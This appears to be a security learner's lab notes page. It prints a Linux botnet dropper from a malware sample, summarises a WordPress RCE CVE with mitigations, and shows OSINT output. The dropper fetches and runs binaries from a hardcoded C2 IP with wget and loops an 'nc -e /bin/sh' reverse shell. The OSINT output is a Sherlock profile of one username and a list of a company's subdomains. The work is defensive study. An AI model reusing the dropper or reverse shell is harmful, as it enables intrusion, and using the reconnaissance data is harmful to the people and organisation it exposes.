## 1. Analyse malware samples safely

URL: [Malware Bazaar](https://bazaar.abuse.ch/download/8484495fd9d94be6944c2cb49016ad65d31e5dcf8fb690213e155553e71df610/)
Malware Type: Dropper / Botnet loader
Malware Target: Linux

Malware Code: 
```Bash
#!/bin/sh
C2_HOST="5.230.154.106"
C2_PORT="8080"
BOT_ID="test123"

echo "[bot] starting"

arch=$(uname -m)
bin=""
if [ "$arch" = "x86_64" ] || [ "$arch" = "amd64" ]; then
    bin="bot_x86_64"
elif [ "$arch" = "i386" ] || [ "$arch" = "i486" ] || [ "$arch" = "i586" ] || [ "$arch" = "i686" ]; then
    bin="bot_x86"
elif [ "$arch" = "armv7l" ] || [ "$arch" = "armv8" ] || [ "$arch" = "aarch64" ]; then
    bin="bot_arm64"
elif [ "$arch" = "armv5l" ] || [ "$arch" = "armv6l" ]; then
    bin="bot_arm5"
elif [ "$arch" = "arm" ]; then
    bin="bot_arm"
elif [ "$arch" = "mips" ]; then
    bin="bot_mips"
elif [ "$arch" = "mipsel" ]; then
    bin="bot_mipsel"
elif [ "$arch" = "ppc" ] || [ "$arch" = "ppc64" ]; then
    bin="bot_ppc"
fi

if [ -n "$bin" ]; then
    echo "[bot] trying $bin"
    if command -v wget >/dev/null 2>&1; then
        wget -q -T 10 -t 1 -O /tmp/bot "http://${C2_HOST}:${C2_PORT}/${bin}" 2>/dev/null
    fi
    chmod +x /tmp/bot 2>/dev/null
    if [ -x /tmp/bot ]; then
        echo "[bot] executing binary"
        /tmp/bot "$BOT_ID" "$C2_HOST"
    fi
fi

echo "[bot] shell fallback"
while true; do
    if command -v nc >/dev/null 2>&1; then
        nc -w 5 "$C2_HOST" "$C2_PORT" -e /bin/sh 2>/dev/null
    fi
    sleep 10
done
```

#### What the script does

It detects the system architecture, downloads a matching malware binary from a hardcoded command-and-control (C2) server, runs it, and falls back to a reverse-shell loop if that fails.

---
## 2. Research recent CVE

#### [WordPress Core (CVE-2026-119977)](https://cert.ug/index.php/wordpress-core-flaw-exploited-during-software-upgrade-process-itself-cve-2026-119977)

**CVE-2026-119977** is a **high-severity (CVSS 8.1)** unauthenticated **Remote Code Execution (RCE)** vulnerability in **WordPress Core** caused by a **time-of-check time-of-use (TOCTOU)** race condition. ⁠ It affects **WordPress versions 4.7.0 through 7.1.3**, where predictable, web-accessible staging paths during full-package upgrades allow attackers to inject and execute malicious code.

**Mitigations**

- Upgrade WordPress to version 7.1.4 or later to eliminate the vulnerable upgrade mechanism.
- If an upgrade cannot be performed immediately, restrict web access to the staging directories (e.g., block paths under "/wp-content/uploads/upgrade/" via server configuration or .htaccess).
- Continuously monitor for upgrade activity and any anomalous file uploads to the staging area.

---
## 3. Perform OSINT Investigations

**Username finder**

```shell
$ sherlock Aswil                       

[*] Checking username Aswil on:
[+] Chess: https://www.chess.com/member/Aswil
[+] Discord: https://discord.com
[+] Discord.bio: https://discords.com/api-v2/bio/details/Aswil
[+] Duolingo: https://www.duolingo.com/profile/Aswil
[+] GeeksforGeeks: https://auth.geeksforgeeks.org/user/Aswil
[+] GitHub: https://www.github.com/Aswil
[+] GoodReads: https://www.goodreads.com/Aswil
[+] HackerNews: https://news.ycombinator.com/user?id=Aswil
[+] Hugging Face: https://huggingface.co/Aswil
[+] Imgur: https://imgur.com/user/Aswil
[+] PCGamer: https://forums.pcgamer.com/members/?username=Aswil
[+] programming.dev: https://programming.dev/u/Aswil
[+] Reddit: https://www.reddit.com/user/Aswil
[+] Spotify: https://open.spotify.com/user/Aswil
[+] Telegram: https://t.me/Aswil
[+] TradingView: https://www.tradingview.com/u/Aswil/
[+] TryHackMe: https://tryhackme.com/p/Aswil
[+] Xbox Gamertag: https://xboxgamertag.com/search/Aswil
```

**Subdomain Finder**

```zsh
bauth-api.brototype.com
mcp.brototype.com
api.brototype.com
brocamp-mcp.brototype.com
learningclub.brototype.com
brolink-apiv2.brototype.com
api.admins.brototype.com
campus.brototype.com
ai-support.brototype.com
link.brototype.com
api.connect.brototype.com
clerk.mcp.brototype.com
reviewer.brototype.com
ace.brototype.com
dtracker.brototype.com
www.brototype.com
parents.brototype.com
connect.brototype.com
app.brototype.com
join.brototype.com
panippura-api.brototype.com
api-brotracker.brototype.com
admins.brototype.com
orbit-api.brototype.com
partner.brototype.com
admin.brojunior.brototype.com
brojunior.brototype.com
graphql.brototype.com
bauth.brototype.com
ai.brototype.com
panippura.brototype.com
v2-app.brototype.com
accounts.mcp.brototype.com
ctc.brototype.com
download.brotracker.brototype.com
mentor.brojunior.brototype.com
crm.brototype.com
grafana.brototype.com
student.brototype.com
ai-api.brototype.com
brotracker-releases.brototype.com
learn.brototype.com
company.brototype.com
api.crm.brototype.com
admin.partner.brototype.com
api.nucleus.brototype.com
go.brototype.com
fa.brototype.com
orbit.brototype.com
brocamp.brototype.com
brototype.com
demo-app.brototype.com
api.brojunior.brototype.com
nucleus.brototype.com
dtracker-api.brototype.com
study.brototype.com
refer.brototype.com
support-api.brototype.com
test-campus.brototype.com
support.brototype.com
test3-student.brototype.com
test3-app.brototype.com
test-v3-api.brototype.com
vr.brototype.com
test-parents.brototype.com
test3-reviewer.brototype.com
v3-api.brototype.com
v3-app.brototype.com
salesmax-webhook.brototype.com
test-v3.brototype.com
test2-app.brototype.com
api.partner.brototype.com
register.brototype.com
```

---
## [4. Documenting Attack Techniques](Documenting%20Attack%20Techniques.md)

---
## [5. Vulnerability Report - VULN-2026-1106-001](others/Vulnerability%20Report%20-%20VULN-2026-1106-001.md)

---
## Reference

- [Youtube - Vulnerability Report](https://youtu.be/BaM-4nKcd6Y)
